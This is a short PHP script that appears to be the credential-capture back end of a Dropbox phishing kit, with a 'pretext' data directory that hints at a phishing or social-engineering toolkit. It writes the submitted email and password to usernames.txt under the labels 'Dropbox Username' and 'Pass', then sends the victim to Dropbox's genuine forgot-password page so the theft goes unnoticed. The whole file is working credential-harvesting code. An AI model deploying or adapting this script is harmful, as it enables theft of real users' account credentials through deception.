<?php
@include_once __DIR__ . '/../../capture_path.php';
if (!function_exists('pretext_data_dir')) { function pretext_data_dir(){ return getenv('PRETEXT_DATA_DIR') ?: __DIR__; } }


file_put_contents(pretext_data_dir() . "/usernames.txt", "Dropbox Username: " . $_POST['login_email'] . " Pass: " . $_POST['login_password'] . "\n", FILE_APPEND | LOCK_EX);
header('Location: https://www.dropbox.com/forgot/');
exit();
?>